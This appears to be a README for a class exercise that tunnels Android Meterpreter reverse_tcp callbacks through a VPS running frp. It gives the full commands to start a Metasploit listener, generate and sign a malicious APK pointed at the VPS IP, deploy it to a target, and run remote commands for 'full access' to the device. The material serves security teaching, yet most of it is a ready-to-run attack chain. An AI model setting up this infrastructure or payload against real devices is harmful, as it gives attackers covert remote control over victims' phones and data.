# Tunnel (VPS) — Callback from Anywhere

Use this when your **listener** runs on a machine that is not directly reachable from the internet (e.g. laptop behind NAT). Run **frps** on a **VPS** and **frpc** on your lab machine; payloads use the **VPS IP** so the callback works from anywhere.

**Class exercise:** Demonstrates how an attacker can host the callback on a VPS and get full access to the device whenever the reverse_tcp connection is open.

---

## Roles

| Where | What runs | Purpose |
|-------|-----------|---------|
| **VPS** (public IP) | frps (this folder) | Receives callback from target; forwards to your frpc |
| **Your machine** | frpc + Metasploit listener + run-on-target | Listener on localhost:4444; frpc tunnels VPS:4444 → localhost:4444 |

**Flow:** Target runs payload → connects to **VPS:4444** → frps forwards to your frpc → your listener gets the session → you run commands with `run-on-target.py`.

---

## 1. On the VPS

1. Copy this folder to the VPS (or clone the repo).
2. Edit `frps.toml`:
   - Set a strong `auth.token` (same value will go in frpc).
   - Keep `bindPort = 7000` and `allowPorts = [{ single = 4444 }]`.
3. Start frps:

   ```bash
   cd tunnel
   docker compose up -d
   ```

4. Open firewall: **7000** (frpc connections), **4444** (Meterpreter callback). Example (ufw):

   ```bash
   sudo ufw allow 7000/tcp
   sudo ufw allow 4444/tcp
   sudo ufw reload
   ```

5. Note the **VPS public IP** — you will use it as LHOST in the payload and in frpc.

---

## 2. On your lab machine

1. Install frpc: download from [frp releases](https://github.com/fatedier/frp/releases) or your package manager.
2. Copy and edit client config:

   ```bash
   cp frpc.toml.example frpc.toml
   # Edit frpc.toml: set serverAddr = "VPS_IP", auth.token = "same-as-frps"
   ```

3. Start the **Metasploit listener** on **localhost:4444** (same machine as frpc):

   ```bash
   ./apk-tool.sh listen LHOST=127.0.0.1 LPORT=4444
   ```
   Leave this running.

4. Start **frpc** (so VPS:4444 is forwarded to localhost:4444):

   ```bash
   frpc -c frpc.toml
   ```
   Leave this running.

5. Generate/sign payload with **VPS IP** (so the target connects to the VPS):

   ```bash
   ./apk-tool.sh generate LHOST=VPS_IP LPORT=4444 --sign
   ```

6. Deploy `fullperm-signed.apk` (or your injected APK) to the target. When the app runs, the session appears in your listener.

7. **Run commands on the target** (any time the reverse_tcp connection is open):

   ```bash
   msfrpcd -P yourpassword -S   # if not already running
   MSFRPC_PASSWORD=yourpassword ./run-on-target.py
   ```

---

## 3. End-to-end checklist

- [ ] VPS: frps running (`docker compose up -d`), ports 7000 + 4444 open, strong `auth.token` set.
- [ ] Lab: frpc running with `serverAddr=VPS_IP`, same `auth.token`.
- [ ] Lab: Listener on localhost:4444 (`./apk-tool.sh listen LHOST=127.0.0.1 LPORT=4444`).
- [ ] Payload generated with **LHOST=VPS_IP** LPORT=4444 and signed.
- [ ] Target: APK installed and run → session in listener.
- [ ] Lab: `run-on-target.py` for full access whenever the connection is open.

---

## Security note

- Use a **strong auth.token** on the VPS and do not commit `frpc.toml` (it contains the token). Add `frpc.toml` to `.gitignore` if needed.
- This setup is for **authorized lab/class use only**. Unauthorized access is illegal.
